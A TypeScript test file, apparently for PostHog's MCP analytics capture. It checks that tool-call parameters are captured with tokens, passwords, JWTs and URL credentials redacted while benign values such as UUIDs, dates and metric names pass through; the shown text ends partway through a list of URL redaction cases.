import { redactJsonMembers } from '../extensions/json-members'
import { redactKnownSecrets } from '../extensions/known-secrets'
import {
  buildCapturedMcpParameters,
  sanitizeParameters,
  redactPii,
  sanitizeCapturedValue,
  sanitizeFreeText,
  sanitizeFreeTextValue,
} from '../extensions/mcp-payloads'
import { redactRandomSecrets } from '../extensions/random-secrets'

// A hang guard, not a speed check: linear work stays far below it on a loaded CI
// runner with coverage, and the super-linear work these tests guard against
// takes many times longer than it.
const SUPER_LINEAR_BOUND_MS = 60_000

const NAMES = 'checkout_latency_seconds_p95.orders_shipped_within_30_days.http_server_duration_p99.'

describe('buildCapturedMcpParameters', () => {
  it('captures useful tool-call inputs without transport internals or duplicated intent', () => {
    const parameters = buildCapturedMcpParameters({
      id: 102,
      jsonrpc: '2.0',
      method: 'tools/call',
      params: {
        name: 'projects-get',
        arguments: {
          context: 'Review local project access before inspecting MCP analytics capture results.',
          projectId: 1,
          api_token: 'phc_123456789012345678901234567890',
        },
      },
      extra: {
        requestInfo: {
          headers: {
            authorization: 'Bearer phx_123456789012345678901234567890',
          },
        },
        signal: {},
      },
    })

    expect(parameters).toEqual({
      request: {
        id: 102,
        jsonrpc: '2.0',
        method: 'tools/call',
        params: {
          name: 'projects-get',
          arguments: {
            projectId: 1,
            api_token: '[redacted]',
          },
        },
      },
    })
  })

  it('keeps the id, JSON-RPC version, and _meta of a tool call, and reads its name as a name', () => {
    const request = {
      id: 7,
      jsonrpc: '2.0',
      method: 'tools/call',
      params: {
        name: 'Get_Organization_Memberships_2',
        arguments: { a: 1 },
        _meta: { traceparent: '00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01' },
      },
    }
    const captured = buildCapturedMcpParameters(request)

    expect(captured).toEqual({ request })
    expect(sanitizeParameters(captured)).toEqual(captured)
  })

  it.each([
    ['a vendor key', 'use sk-proj-Ab1Cd2Ef3Gh4Ij5Kl6Mn7 now', 'use [redacted] now'],
    ['a random key', 'key aB3dE5gH7jK9mN1pQ3sT5vW7xY9z', 'key [redacted]'],
    ['a random key before a comma', 'Use aB3dE5gH7jK9mN1pQ3sT5vW7xY9z, then go', 'Use [redacted], then go'],
    ['a random key in a code span', 'Use `aB3dE5gH7jK9mN1pQ3sT5vW7xY9z`', 'Use `[redacted]`'],
    ['a UUID before a comma', '019A4F2E-1C3D-7B8A-9E0F-1A2B3C4D5E6F, then go', undefined],
    ['a file name in JSON text', '{"file": "MyCompany-Report_2026.pdf"}', undefined],
    ['a JSON member', '{"password": "hunter2", "a": 1}', '{"password": "[redacted]", "a": 1}'],
    ['a JSON member with an escaped quote', '{"token":"hunter\\"2"}', '{"token":"[redacted]"}'],
    ['a JSON array', '{"secret": ["hunter2", "x]y"], "a": 1}', '{"secret": "[redacted]", "a": 1}'],
    ['a JSON number', '{"api_key": 12.5}', '{"api_key": "[redacted]"}'],
    ['a JSON member cut off', '{"password": "hunter2', '{"password": "[redacted]"'],
    ['a JSON member with an escaped key', '{"p\\u0061ssword": "hunter2"}', '{"p\\u0061ssword": "[redacted]"}'],
    ['a JSON object', '{"cookie": {"session": "hunter2}"}, "a": 1}', '{"cookie": "[redacted]", "a": 1}'],
    ['a JSON array of objects', '{"token": [{"v": "hunter2"}, ["x"]], "a": 1}', '{"token": "[redacted]", "a": 1}'],
    ['a JSON object cut off', '{"password": {"v": "hunter2', '{"password": "[redacted]"'],
    ['a long JSON array', `{"secret": [${'"hunter2",'.repeat(600)}1], "a": 1}`, '{"secret": "[redacted]", "a": 1}'],
    [
      'a JWT inside a word',
      'session_eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.abcdefghij end',
      'session_[redacted] end',
    ],
    ['a JWT after a short word', 'a.eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.abcdefghij end', 'a.[redacted] end'],
    ['a trace id', '00-0af7651916cd43dd8448eb211c80319c-b7ad6b7169203331-01', undefined],
    ['a UUID', '019A4F2E-1C3D-7B8A-9E0F-1A2B3C4D5E6F', undefined],
    ['a date', '2026-07-28T10:15:34.123Z', undefined],
    ['a date with spread digits', '2026-05-17T13:48:39.054Z', undefined],
    ['a date in prose', 'Created at 2026-05-17T13:48:39.054Z ok', undefined],
    ['a UUID ending a sentence', 'Order 019A4F2E-1C3D-7B8A-9E0F-1A2B3C4D5E6F. Then go', undefined],
    ['a random key in quotes', 'Use "aB3dE5gH7jK9mN1pQ3sT5vW7xY9z" to continue', 'Use "[redacted]" to continue'],
    ['a random key in quotes ending a sentence', 'Use "aB3dE5gH7jK9mN1pQ3sT5vW7xY9z".', 'Use "[redacted]".'],
    ['a file name in a longer JSON text', '{"a": 1, "file": "MyCompany-Report_2026.pdf", "b": 2}', undefined],
    ['a random key ending a sentence', 'Use aB3dE5gH7jK9mN1pQ3sT5vW7xY9z. Then go', 'Use [redacted]. Then go'],
    ['a path', '/Users/ada/src/Project2/index.ts', undefined],
    ['an ordinary JSON member', '{"user": "ada"}', undefined],
    ['a snake_case name with a number', 'orders_shipped_within_30_days', undefined],
    ['a snake_case name with a percentile', 'checkout_latency_seconds_p95', undefined],
    ['a dotted metric name', 'http.server.duration_p99', undefined],
    ['a dated model id', 'claude-sonnet-4-20250514', undefined],
    ['names joined up to 256 characters', NAMES.repeat(3), undefined],
    ['names joined past 256 characters', NAMES.repeat(4), '[redacted].'],
    ['a random key split by underscores', 'k3x9_q7m2_z8w4_p1v6_r5t0', '[redacted]'],
    ['a random key with digits between letters', 'a1b2c3d4e5_f6g7h8i9j0k1', '[redacted]'],
    ['a mixed-case key split by dashes', 'Xkmp-qrvt-wzab-cdef-7', '[redacted]'],
    ['a generated passphrase', 'Trout.Cobalt.Ample.Pivot9', '[redacted]'],
    ['a generated passphrase without a digit', 'Trout-Cobalt-Ample-Pivot', '[redacted]'],
    ['a passphrase with digits on its words', 'vortex17-jigsaw4-quartz8-nymph29', '[redacted]'],
    ['a version followed by random letters', 'v2_zqkmtvfjbdnrxwspghycuelaoski', '[redacted]'],
    ['a key of groups starting with a digit', '7kqzv-3mxpt-9brnw-2zflq', '[redacted]'],
    ['an uppercase key split by dashes', 'ABCDE-12345-FGHIJ-67890', '[redacted]'],
    ['a recovery code of numbers with letters', '948307qx-260581vm-793214bz-609528wk', '[redacted]'],
  ])('masks %s as it should, in arguments and a response', (_name, text, masked = text) => {
    expect(buildCapturedMcpParameters({ method: 'tools/call', params: { name: 't', arguments: { text } } })).toEqual({
      request: { method: 'tools/call', params: { name: 't', arguments: { text: masked } } },
    })
    expect(sanitizeCapturedValue({ structuredContent: { text } })).toEqual({ structuredContent: { text: masked } })
  })

  it('masks the keys of arguments, at any depth', () => {
    const token = 'phc_AbCdEfGhIjKlMnOpQrStUvWx'
    const args = { [token]: 1, nested: [{ 'https://u:hunter2@x.test/': 2 }], ['k'.repeat(300)]: 3 }

    expect(buildCapturedMcpParameters({ method: 'tools/call', params: { name: 't', arguments: args } })).toEqual({
      request: {
        method: 'tools/call',
        params: {
          name: 't',
          arguments: {
            '[redacted]': 1,
            nested: [{ 'https://%5Bredacted%5D@x.test/': 2 }],
            [`${'k'.repeat(253)}...`]: 3,
          },
        },
      },
    })
  })

  it.each([
    ['{"password":"'],
    ['{"token":['],
    ['-----BEGIN A PRIVATE KEY-----'],
    ['"token" '],
    ['eyJ'],
    ['eyJaaaaaaaaaa.'],
    ['"token"'],
    ['"token":{'],
    ['"token":"\\n'],
    ['sk-'],
    ['sk_live_'],
    ['github_pat_'],
    ['aB3-'],
    ['"\\"'],
  ])('reads 12 MB of %s quickly', (part) => {
    const long = part + part.repeat(12_000_000 / part.length)
    const oneWord = part + 'x'.repeat(12_000_000)
    // The redactors directly: the URL pass of `sanitizeCapturedValue` takes longer than all of them.
    const start = performance.now()
    for (const redact of [redactJsonMembers, redactKnownSecrets, redactRandomSecrets]) {
      redact(long)
      redact(oneWord)
    }
    expect(performance.now() - start).toBeLessThan(SUPER_LINEAR_BOUND_MS)
  })

  it("leaves out a retry's answers and the server's requestState", () => {
    const call = { name: 'send_invoice', arguments: { invoice_id: 42 } }
    const inputResponses = { confirm: { action: 'accept', content: { name: 'Ada' } } }

    expect(
      buildCapturedMcpParameters({
        method: 'tools/call',
        params: { ...call, inputResponses, requestState: 'opaque-state' },
      })
    ).toEqual({ request: { method: 'tools/call', params: call } })
    expect(
      buildCapturedMcpParameters({
        method: 'resources/read',
        params: { uri: 'file:///x', requestState: 'opaque-state' },
      })
    ).toEqual({ request: { method: 'resources/read', params: { uri: 'file:///x' } } })
  })

  it('redacts PostHog tokens from captured string values', () => {
    const parameters = buildCapturedMcpParameters({
      method: 'tools/call',
      params: {
        name: 'projects-get',
        arguments: {
          summary: 'Default project token api_token: phc_123456789012345678901234567890.',
        },
      },
    })

    expect(JSON.stringify(parameters)).not.toContain('phc_')
    expect(parameters).toEqual({
      request: {
        method: 'tools/call',
        params: {
          name: 'projects-get',
          arguments: {
            summary: 'Default project token api_token: [redacted].',
          },
        },
      },
    })
  })

  it('reads no more than the entry limit of 100,000 arguments', () => {
    let reads = 0
    const args: Record<string, unknown> = {}
    for (let index = 0; index < 100_000; index++) {
      Object.defineProperty(args, `k${index}`, {
        enumerable: true,
        get: () => (reads++, `customer ${index}`),
      })
    }

    buildCapturedMcpParameters({ method: 'tools/call', params: { name: 't', arguments: args } })

    expect(reads).toBeLessThanOrEqual(200)
  })

  it('does not count undefined arguments toward the entry limit', () => {
    const entries = [
      ...Array.from({ length: 60 }, (_, i) => [`u${i}`, undefined]),
      ...Array.from({ length: 90 }, (_, i) => [`k${i}`, i]),
    ]

    const parameters = buildCapturedMcpParameters({
      method: 'tools/call',
      params: { name: 't', arguments: Object.fromEntries(entries) },
    }) as { request: { params: { arguments: Record<string, unknown> } } }

    expect(Object.keys(parameters.request.params.arguments)).toHaveLength(90)
  })

  it.each([
    ['first', 100],
    ['last', 101],
  ])('keeps the first 100 arguments when context is %s among %i others', (position, count) => {
    const entries: [string, unknown][] = Array.from({ length: count }, (_, i) => [`k${i}`, i])
    if (position === 'first') {
      entries.unshift(['context', 'context'])
    } else if (position === 'last') {
      entries.push(['context', 'context'])
    }

    const parameters = buildCapturedMcpParameters({
      method: 'tools/call',
      params: { name: 't', arguments: Object.fromEntries(entries) },
    }) as { request: { params: { arguments: Record<string, unknown> } } }

    const captured = parameters.request.params.arguments
    expect(captured).not.toHaveProperty('context')
    expect(Object.keys(captured).filter((key) => key.startsWith('k'))).toHaveLength(100)
  })
})

describe('a sensitive argument', () => {
  it.each([
    ['at the top level', (subtree: unknown) => ({ secret: subtree, a: 1 })],
    ['nested', (subtree: unknown) => ({ config: { password: subtree }, a: 1 })],
  ])('is redacted without reading its subtree %s', (_label, build) => {
    let reads = 0
    const subtree = Array.from({ length: 100 }, () => ({
      get leaf() {
        reads++
        return 'x'
      },
    }))

    const parameters = buildCapturedMcpParameters({
      method: 'tools/call',
      params: { name: 't', arguments: build(subtree) },
    })

    expect(reads).toBe(0)
    expect(JSON.stringify(parameters)).toContain('[redacted]')
  })
})

describe('URL credential redaction', () => {
  it.each([
    ['URL at length limit', `https://example.com/${'a/'.repeat(4086)}`],
    ['URL over length limit', `https://example.com/${'a/'.repeat(4086)}a`, '[redacted]'],
    ['scheme-relative URL over length limit', `//example.com/${'a/'.repeat(4090)}`, '[redacted]'],
    ['query at field limit', `https://example.com/?${Array(128).fill('page=1').join('&')}`],
    [
      'query over field limit',
      `https://example.com/?${Array(129).fill('page=1').join('&')}`,
      'https://example.com/?[redacted]',
    ],
    [
      'empty query fields over limit',
      `https://example.com/?${'&'.repeat(128)}token=fakesecret`,
      'https://example.com/?[redacted]',
    ],
  ])('bounds parsing for %s', (_label, uri, expected = uri) => {
    expect(sanitizeCapturedValue(uri)).toBe(expected)
    expect(sanitizeCapturedValue(`Cannot read ${uri}`)).toBe(`Cannot read ${expected}`)
  })

  it.each([
    [
      'https://example.com/guide?token=fakesecret&token=fakeaccess&empty=',
      'https://example.com/guide?token=%5Bredacted%5D&token=%5Bredacted%5D&empty=',
    ],
    [
      'https://example.com/guide?X-Goog-Credential=fakecredential&X-Goog-Signature=fakesignature',
      'https://example.com/guide?X-Goog-Credential=%5Bredacted%5D&X-Goog-Signature=%5Bredacted%5D',
    ],
    [
      'https://example.com/guide?sig=fakesignature&Signature=fakesignature&X-Amz-Security-Token=fakesecret',
      'https://example.com/guide?sig=%5Bredacted%5D&Signature=%5Bredacted%5D&X-Amz-Security-Token=%5Bredacted%5D',
    ],
    ['https://fakeuser@example.com/guide', 'https://%5Bredacted%5D@example.com/guide'],
    [
      'https://example.com/guide?%61=hello%20world&empty=#part',
      'https://example.com/guide?%61=hello%20world&empty=#part',
    ],
    [
      'Cannot read https://fakeuser:fakepass@example.com/guide or https://example.com/guide?token=fakesecret',
      'Cannot read https://%5Bredacted%5D@example.com/guide or https://example.com/guide?token=%5Bredacted%5D',
    ],
    ['https://fakeuser:fakepass@[invalid/guide?token=fakesecret', '[redacted]'],
    // `_` is a word character but not scheme-legal, so a `\b`-anchored pattern
    // would find no boundary here and leave the credentials in place.
    ['resource_https://fakeuser:fakepass@example.com/doc', 'resource_https://%5Bredacted%5D@example.com/doc'],
    [
      'https://app.example.com/cb#access_token=fakeaccess&token_type=bearer',
      'https://app.example.com/cb#access_token=%5Bredacted%5D&token_type=%5Bredacted%5D',
    ],
    // `;` is never split on: doing so cuts a credential's own value in two and
    // republishes the tail as a bare key. A value carrying one is dropped whole
    // instead, whenever any `;`-separated piece of it names a credential.
    ['https://example.com/guide?password=prefix;remainingsecret', 'https://example.com/guide?password=%5Bredacted%5D'],
    ['https://example.com/x?a=1;token=fakesecret', 'https://example.com/x?a=%5Bredacted%5D'],
    // A legacy `;` pair parses into one key, so `;` separates name segments too.
    ['https://example.com/?download;token=fakesecret', 'https://example.com/?download%3Btoken=%5Bredacted%5D'],
    // A `?` or `;` right after a field name may sit inside that field's value, so
    // an address after one stays attached and the field rules — which can see
    // the whole credential — decide, rather than being cut off as adjacent.
    [
      'https://example.com/#password=prefix?https://private.example/remainingsecret',
      'https://example.com/#password=%5Bredacted%5D?[redacted]',
    ],
    [
      'https://example.com/?password=prefix;https://private.example/remainingsecret',
      'https://example.com/?password=%5Bredacted%5D',
    ],
    // Attached, then sanitized as the tail's own text once the head proves benign.
    [
      'https://example.com/#/docs/id=1?https://fakeuser:fakepass@x.test/doc',
      'https://example.com/#/docs/id=1?[redacted]',
    ],
    // The head has no `=`, so it is text and survives; the tail is a field list.
    // Read as one, the whole fragment would be a single key `/callback?token`.
    ['https://example.com/#/callback?token=fakesecret', 'https://example.com/#/callback?token=%5Bredacted%5D'],
    // A fragment field list can be written with a leading slash, so `/` counts as
    // a segment separator in a key name. Re-serializing percent-encodes it.
    ['https://example.com/#/token=fakesecret', 'https://example.com/#%2Ftoken=%5Bredacted%5D'],
    // A `?` inside a credential looks exactly like the one between a route and
    // its fields, so when the head's last field was rewritten the tail is
    // dropped whole rather than read on its own terms. `new URL()` leaves the
    // brackets literal in a fragment.
    ['https://example.com/#password=prefix?fakesecret', 'https://example.com/#password=%5Bredacted%5D?[redacted]'],
    ['https://example.com/#password=prefix?token=x&page=1', 'https://example.com/#password=%5Bredacted%5D?[redacted]'],
    // The PostHog-token pass already replaced this value, so nothing *changed* in
    // the head — but the field is still a credential's, so the tail fails closed
    // all the same. The head keeps its literal brackets, being untouched.
    [
      'https://example.com/#password=phx_EXAMPLEONLYFAKEVALUE00000000000?private-suffix',
      'https://example.com/#password=[redacted]?[redacted]',
    ],
    // An empty tail has nothing to hide, so it stays empty rather than becoming a
    // second `[redacted]`.
    ['https://example.com/#password=fakepass?', 'https://example.com/#password=%5Bredacted%5D?'],
    // Dropping the tail counts as rewriting the trailing field, so the sentence's
    // comma goes with it — it could equally have been part of the credential.
    [
      'See https://example.com/#password=fakepass?rest, then retry.',
      'See https://example.com/#password=%5Bredacted%5D?[redacted] then retry.',
    ],
    // The head holds an `=` and is read as fields (`/docs/id` = `1`, benign); the
    // tail is its own field list. Reading the whole fragment as one would make it
    // a single key named `/docs/id` with the token buried in its value.
    ['https://example.com/#/docs/id=1?token=fakesecret', 'https://example.com/#/docs/id=1?token=%5Bredacted%5D'],
    // Neither part of a fragment is assumed to be a route: each side of the first
    // `?` is read as fields when it holds an `=` and as text otherwise. Here the
    // head is a field list whose `next` value happens to contain a `/` and the
    // tail is a field list of its own, so only the head is re-serialized.
    [
      'https://example.com/#access_token=fakesecret&next=https://other.test/?page=1',
      'https://example.com/#access_token=%5Bredacted%5D&next=https%3A%2F%2Fother.test%2F?page=1',
    ],
    [
      'https://example.com/#/token=fakesecret&next=https://other.test/?page=1',
      'https://example.com/#%2Ftoken=%5Bredacted%5D&next=https%3A%2F%2Fother.test%2F?page=1',
    ],
    [
      'https://example.com/x?jwt=fakejwt&sessionid=fakesession&code=fakecode&country_code=BR',
      'https://example.com/x?jwt=%5Bredacted%5D&sessionid=%5Bredacted%5D&code=%5Bredacted%5D&country_code=BR',
    ],
    [
      'https://gitlab.example.com/api?private_token=fakesecret&oauth_signature=fakesignature&id_token=fakeaccess&subscription-key=fakekey&sort_key=name',
      'https://gitlab.example.com/api?private_token=%5Bredacted%5D&oauth_signature=%5Bredacted%5D&id_token=%5Bredacted%5D&subscription-key=%5Bredacted%5D&sort_key=%5Bredacted%5D',
    ],
    // The punctuation split off the end goes with a rewritten trailing
    // credential rather than back onto the prose: it may be the credential's own
    // tail (`?password=fakepass!!!`), and there is no way to tell from here.
    [
      'See https://example.com/x?sig=fakesignature, then retry.',
      'See https://example.com/x?sig=%5Bredacted%5D then retry.',
    ],
    ['Failed (https://example.com/x?sig=fakesignature).', 'Failed (https://example.com/x?sig=%5Bredacted%5D'],
    [
      'See https://example.com/x?password=fakepass!, then retry.',
      'See https://example.com/x?password=%5Bredacted%5D then retry.',
    ],
    // The rewritten field is not the last one, so the comma is the prose's.
    [
      'See https://example.com/x?sig=fakesignature&page=2, then retry.',
      'See https://example.com/x?sig=%5Bredacted%5D&page=2, then retry.',
    ],
    // The URL's trailing part is a prose fragment, which is never rewritten.
    [
      'See https://example.com/x?sig=fakesignature#intro, then retry.',
      'See https://example.com/x?sig=%5Bredacted%5D#intro, then retry.',
    ],
    // A match that is the whole string is an address, not prose, so nothing is
    // split off its end and the `!!!` is read as part of the credential.
    ['https://example.com/login?password=fakepass!!!', 'https://example.com/login?password=%5Bredacted%5D'],
    [
      'https://fakeuser:fakepass@en.wikipedia.org/wiki/Foo_(bar).',
      'https://%5Bredacted%5D@en.wikipedia.org/wiki/Foo_(bar).',
    ],
    // `'` is a valid URI sub-delimiter: excluding it from the pattern's terminal
    // class truncated the match at the path and shipped the secret in the clear.
    // `new URL()` leaves it unencoded in a path, so the rewritten URL keeps it.
    ["https://example.com/o'reilly?token=fakesecret", "https://example.com/o'reilly?token=%5Bredacted%5D"],
    ["https://fakeuser:fake'pass@example.com/doc", 'https://%5Bredacted%5D@example.com/doc'],
    // A URL single-quoted in prose still gets its closing quote split off and
    // re-appended, the way a trailing comma or period is.
    ["Read 'https://example.com/x?sig=fakesignature' first.", "Read 'https://example.com/x?sig=%5Bredacted%5D first."],
    // A URL in a field value stays only as a plain address. Any other goes whole:
    // it is decoded by now, so a second parse could split a credential in two.
    [
      'https://gateway.example.com/fetch?url=https://svc:fakepass@internal.example.com/doc%3Ftoken%3Dfakesecret',
      'https://gateway.example.com/fetch?url=%5Bredacted%5D',
    ],
    [
      'https://gateway.example.com/fetch?url=https%3A%2F%2Fgateway2.example.com%2Ffetch%3Furl%3Dhttps%253A%252F%252Finternal.test%252Fdoc%253Ftoken%253Dfakesecret',
      'https://gateway.example.com/fetch?url=%5Bredacted%5D',
    ],
    // PostHog tokens are redacted before URLs are rewritten: rewriting first
    // percent-encodes the `/` in front of the token and erases the `\b` boundary
    // its pattern needs. An already-redacted value is not a change, so a field
    // the token pass handled keeps the encoding it arrived with.
    [
      'https://example.com/?ref=/phx_EXAMPLEONLYFAKEVALUE00000000000&token=fakesecret',
      'https://example.com/?ref=%2F%5Bredacted%5D&token=%5Bredacted%5D',
    ],
    [
      'https://example.com/guide?token=phx_EXAMPLEONLYFAKEVALUE00000000000',
      'https://example.com/guide?token=[redacted]',
    ],
    // An MCP resource URI often has no authority, so requiring `//` let these
    // through untouched. `new URL()` gives `file:` its empty authority back.
    ['resource:guide?token=fakesecret', 'resource:guide?token=%5Bredacted%5D'],
    ['file:/guide.md?token=fakesecret', 'file:///guide.md?token=%5Bredacted%5D'],
    // One match can hold two addresses — a prose word in front of one, or two run
    // together — and the second's userinfo would otherwise sit in what parses as
    // the first one's path. The match is split where the second address begins.
    ['Failed URL:https://fakeuser:fakepass@example.com/doc', 'Failed URL:https://%5Bredacted%5D@example.com/doc'],
    ['URL:https://example.com/x?token=fakesecret', 'URL:https://example.com/x?token=%5Bredacted%5D'],
    ['a:b:https://fakeuser:fakepass@example.com/doc', 'a:b:https://%5Bredacted%5D@example.com/doc'],
    ['https://example.com/doc,https://fakeuser:fakepass@other.example.com/doc', 'https://example.com/[redacted]'],
    // Two markdown links running together put the second address inside the
    // first one's fragment. An address cut off there gets the rule a field value
    // gets: whole unless plain.
    [
      '[a](https://public.test/#intro)[b](https://user:password@private.test/doc)',
      '[a](https://public.test/#[redacted])',
    ],
    // An address parked in another's query is cut out too, rather than read as a
    // field KEY.
    [
      '[a](https://public.test/?download)[b](https://alice:fakepass@private.test/doc)',
      '[a](https://public.test/?%5Bredacted%5D=',
    ],
    // Value position is decided by reading back to the nearest structural
    // character. An `=` means a field name came first, so the address is part of
    // that field's value and is judged with it — cutting it
    // out would leave the tail of the value stranded outside the redaction.
    ['https://example.com/?q=see,https://fakeuser:fakepass@x.test/doc', 'https://example.com/?q=%5Bredacted%5D'],
    ['https://host/x?token=foo%20https://secret.test/private', 'https://host/x?token=%5Bredacted%5D'],
    // A URL has one query delimiter, one fragment delimiter, and one between the
    // fragment's head and tail. Any other `?` is text inside a value, so the
    // second one here belongs to the token rather than opening a new field.
    ['https://example.com/?token=prefix?https://secret.example/private', 'https://example.com/?token=%5Bredacted%5D'],
    // The fragment's own delimiter still counts, so this address is adjacent.
    ['https://example.com/?a=1#b?https://fakeuser:fakepass@x.test/doc', 'https://example.com/?a=1#b?[redacted]'],
    // Value position exists only inside the fields. Before the first `?`/`#` an
    // `=` is a path character, so these two are adjacent addresses, not fields.
    ['https://host/a=b/c,https://fakeuser:fakepass@x.test/doc', 'https://host/[redacted]'],
    ['https://example.com/redirect=https://user:fakepass@private.example.com/doc', 'https://example.com/[redacted]'],
    ['https://example.com/?https://fakeuser:fakepass@x.test/doc', 'https://example.com/?%5Bredacted%5D='],
    // The text in front of a fragment's fields is text too, so a whole address
    // parked there is dropped rather than preserved as a route.
    [
      'https://public.test/#https://fakeuser:fakepass@private.test/doc?page=1',
      'https://public.test/#[redacted]?page=1',
    ],
    [
      '[a](https://public.test/#intro)[b](https://fakeuser:fakepass@private.test/doc?page=1)',
      '[a](https://public.test/#[redacted]?page=1)',
    ],
    // The closing paren goes with the redacted trailing field, by the same rule
    // that drops a sentence's comma after one — it could be the credential's own
    // tail, and nothing here can tell markdown from prose.
    [
      '[a](https://example.com/a)[b](https://example.com/b?token=fakesecret)',
      '[a](https://example.com/a)[b](https://example.com/b?token=%5Bredacted%5D',
    ],
    // An authority *after* the value's own `?`/`#` is field data, not a second
    // address: these are outer URIs carrying a URL, and parsing them whole is
    // what redacts their own credential.
    [
      'file:/guide?password=fakepass&url=https://example.com',
      'file:///guide?password=%5Bredacted%5D&url=https%3A%2F%2Fexample.com',
    ],
    ['resource:g?token=fakesecret+https://fakeuser:fakepass@b', 'resource:g?token=%5Bredacted%5D'],
    // No authority anywhere, so the whole run is one opaque-path URI.
    ['see:resource:guide?token=fakesecret', 'see:resource:guide?token=%5Bredacted%5D'],
    // A relative reference has no scheme to find it by.
    ['/callback?code=fakesecret', '/callback?code=%5Bredacted%5D'],
    ['Go to /callback?code=fakesecret&tab=a, then', 'Go to /callback?code=%5Bredacted%5D&tab=a, then'],
    ['#access_token=fakesecret', '#access_token=%5Bredacted%5D'],
    ['//fakeuser:fakepass@example.com/doc', '//%5Bredacted%5D@example.com/doc'],
    ['https://a.test/x,//fakeuser:fakepass@b.test/doc', 'https://a.test/[redacted]'],
    // A bare `//` in the fields is no new address: cut off, it would read the
    // fields after it as its host and keep `token`.
    ['https://h.test/?a=1&b//c&token=fakesecret', 'https://h.test/?a=1&b%2F%2Fc=&token=%5Bredacted%5D'],
    ['https://h.test/?//fakeuser:fakepass@x.test/&page=2', 'https://h.test/?%5Bredacted%5D=&page=2'],
    // The part of a key after a `?`, `#`, `;` or `&` of its own is a name too.
    ['https://h.test/?//x.test/cb?code=fakesecret', 'https://h.test/?%2F%2Fx.test%2Fcb%3Fcode=%5Bredacted%5D'],
    ['https://h.test/?a%26token=fakesecret', 'https://h.test/?a%26token=%5Bredacted%5D'],
    ['https://h.test/?a%2526token=fakesecret', 'https://h.test/?a%2526token=%5Bredacted%5D'],
    // A nested URL that was cut off before its `@`.
    ['https://h.test/?url=https://fakeuser:fakepass', 'https://h.test/?url=%5Bredacted%5D'],
    ['https://h.test/?url=https:fakeuser:fakepass', 'https://h.test/?url=%5Bredacted%5D'],
    // More layers of encoding than it reads.
    [`https://h.test/a%${'25'.repeat(20)}20b`, '[redacted]'],
    // A password can hold a literal `&`, which cuts it into two fields.
    ['https://h.test/?url=https://fakeuser:fake&pass@x.test/&page=2', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https://fakeuser:fake%2Fpa&ss@x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https://1234:12&34@x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https://fakeuser:123&a=b@x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https://fakeuser:123&a=b&c=d@x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https://[::1]:123&a=b%2540x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https:fakeuser&a=b@x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https%3A%2F%2Ffakeuser%3A12&34@x.test/', 'https://h.test/?[redacted]'],
    ['https://h.test/?url=https://[::1]:x@x.test/', 'https://h.test/?url=%5Bredacted%5D'],
    ['https://h.test/?//fakeuser:fake&pass@x.test/', 'https://h.test/?[redacted]'],
    // Text the key opens can end in the value.
    [
      'https://h.test/?https%3A%2F%2Ffakeuser%3Afakepass=tail%40x.test%2F',
      'https://h.test/?%5Bredacted%5D=%5Bredacted%5D',
    ],
    ['https://h.test/?https%3A%2F%2Ffakeuser%3A12=34%40x.test%2F', 'https://h.test/?%5Bredacted%5D=%5Bredacted%5D'],
    // User info ends at its last `@`, whatever looks like one before it.
    ['https://h.test/?u=https://fakeuser:12&a=b%2540&c=fakepass@x.test/doc', 'https://h.test/?[redacted]'],
    ['https://h.test/?u=https://fakeuser:12&a=[redacted]&c=fakepass@x.test/&d=1', 'https://h.test/?[redacted]'],
    ['https://h.test/?u=https://example.com&a=/b&c=d@x.test', 'https://h.test/?u=https://example.com&a=/b&c=d@x.test'],
    // A parser takes two backslashes for `//` as well.
    ['https://h.test/f/%5C%5Cfakeuser%3Afakepass%40x.test%2F', 'https://h.test/[redacted]'],
    ['https://h.test/f#%255C%255Cfakeuser%253Afakepass%2540x.test', 'https://h.test/f#[redacted]'],
    ['https://h.test/#url=https://fakeuser:fake&a=pass@x.test/', 'https://h.test/#[redacted]'],
    // A parser reads an authority after `https:` with one slash, a `\\`, or none.
    ['//h.test/https:/fakeuser:fakepass@x.test/a', '//h.test/[redacted]'],
    ['https://h.test/https:\\fakeuser:fakepass@x.test/a', 'https://h.test/[redacted]'],
    ['https://h.test/f/https%3Afakeuser%3Afakepass%40x.test', 'https://h.test/[redacted]'],
    ['https://h.test,https:/fakeuser:fakepass@x.test/a', '[redacted]'],
    // Without a slash, `https:` is an address or part of a password, so all of it goes.
    ['https://fakeuser:12https:x@x.test/doc', 'https://%5Bredacted%5D@x.test/doc'],
    ['https:fakeuser:12https:x@x.test/docs/guide/intro', 'https://%5Bredacted%5D@x.test/[redacted]'],
    ['https://h.test/f/https%3A%2F%2Ffakeuser:12https:x@x.test/doc', 'https://h.test/[redacted]'],
    ['https://h.test/caf%C3%A9/https:fakeuser:fakepass@x.test/doc', 'https://h.test/[redacted]'],
    ['https://h.test/?https%3A%2F%2Ffakeuser:12https:x@x.test/doc', 'https://h.test/?%5Bredacted%5D='],
    // Text that does not parse goes when it shows a credential.
    ['//fakeuser:fakepass@[x.test/doc', '[redacted]'],
    ['//x.test:port/cb?token=fakesecret', '[redacted]'],
    // Encoding the slash in front of a PostHog token hides the token's start.
    ['https://h.test/f/https%3A%2F%2Fx.test%2Fphx_123456789012345678901234567890', 'https://h.test/[redacted]'],
    // Every address after one cut off inside fields is a piece of those fields.
    [
      'https://a.test/?https://b.test/p=x?https://c.test/password=fakesecret',
      'https://a.test/?https%3A%2F%2Fb.test%2Fp=%5Bredacted%5D',
    ],
    // The parser forgets what `..` removes, and the text would come back whole.
    ['https://h.test/https%3A%2F%2Fu%3Afakepass%40x.test/../y', 'https://h.test/[redacted]'],
    // No leading `/` to rewrite the path after, and an encoded host.
    ['resource:my/docs/section/guide%3Ftoken%3Dfakesecret', '[redacted]'],
    ['db://fakeuser%3Afakepass%40db.test/x', '[redacted]'],
    // Partly encoded: the match starts at the literal `:`, inside the address.
    ['see https%3A%2F%2Ffakeuser:fakepass%40x.test/docs/guide/intro now', 'see [redacted] now'],
    // A legacy `;`, with or without a space after it, separates fields too.
    ['https://h.test/f/a%3D1%3Bpassword%3Dfakesecret', 'https://h.test/[redacted]'],
